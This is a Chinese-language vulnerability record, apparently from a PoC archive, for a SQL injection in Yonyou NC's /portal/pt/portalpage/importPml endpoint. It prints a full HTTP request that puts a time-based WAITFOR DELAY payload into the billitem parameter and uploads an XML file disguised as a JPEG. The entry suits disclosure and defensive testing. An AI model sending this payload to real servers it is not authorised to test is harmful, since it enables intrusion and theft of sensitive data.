---
title: 用友NC importPml SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 用友
product: 用友NC
published: '2024-04-28'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/5d1f63a5-5ad3-4fb4-ae2c-9eac5065e092
biupoc_url: https://poc.biu.life/ti/VlwzDSyOPx6k6oiixq3KxgKh_T8V4AXzLDXR7IlLxctHW-p7qbhGzUXVsHoRHK3RcvoCU7-xnAJrzH0
references:
- https://mrxn.net/jswz/yonyou-nc-portalpage-importPml-billitem-sqli.html
- https://www.ddpoc.com/DVB-2024-6685.html
- https://cn-sec.com/archives/2639910.html
- https://bdziyi.com/9245/
- https://cn-sec.com/archives/tag/%E7%94%A8%E5%8F%8Bnc
---

# 用友NC importPml SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VlwzDSyOPx6k6oiixq3KxgKh_T8V4AXzLDXR7IlLxctHW-p7qbhGzUXVsHoRHK3RcvoCU7-xnAJrzH0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：用友NC
- **收录日期**：2024-04-28
- **PoC 状态**：Public

## 描述

用友NC系统importPml存在SQL注入漏洞,/portal/pt/portalpage/importPml接口中的billitem参数实现sql注入，从而窃取服务器的敏感信息。

## PoC

```http
POST /portal/pt/portalpage/importPml?pageId=login&billitem=1'WAITFOR+DELAY+'0:0:8'-- HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36
Content-Length: 410
Connection: close
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryH970hbttBhoCyj9V
Accept-Encoding: gzip

------WebKitFormBoundaryH970hbttBhoCyj9V
Content-Disposition: form-data; name="Filedata"; filename="1.jpg"
Content-Type: image/jpeg

<?xml version="1.0" encoding="UTF-8"?>
<page template="adminonerow" version="101"  i18nname="admin-00001"  visibility="0"  isdefault="true" skin="webclassic" level="0"  linkgroup="0000z010000000000002"  ordernum="15">
</page>
------WebKitFormBoundaryH970hbttBhoCyj9V--
```

独立文件：[`pocs/2024/2024_用友nc-importpml-sql注入漏洞.http`](../../pocs/2024/2024_用友nc-importpml-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/5d1f63a5-5ad3-4fb4-ae2c-9eac5065e092
- https://mrxn.net/jswz/yonyou-nc-portalpage-importPml-billitem-sqli.html
- https://www.ddpoc.com/DVB-2024-6685.html
- https://cn-sec.com/archives/2639910.html
- https://bdziyi.com/9245/
- https://cn-sec.com/archives/tag/%E7%94%A8%E5%8F%8Bnc
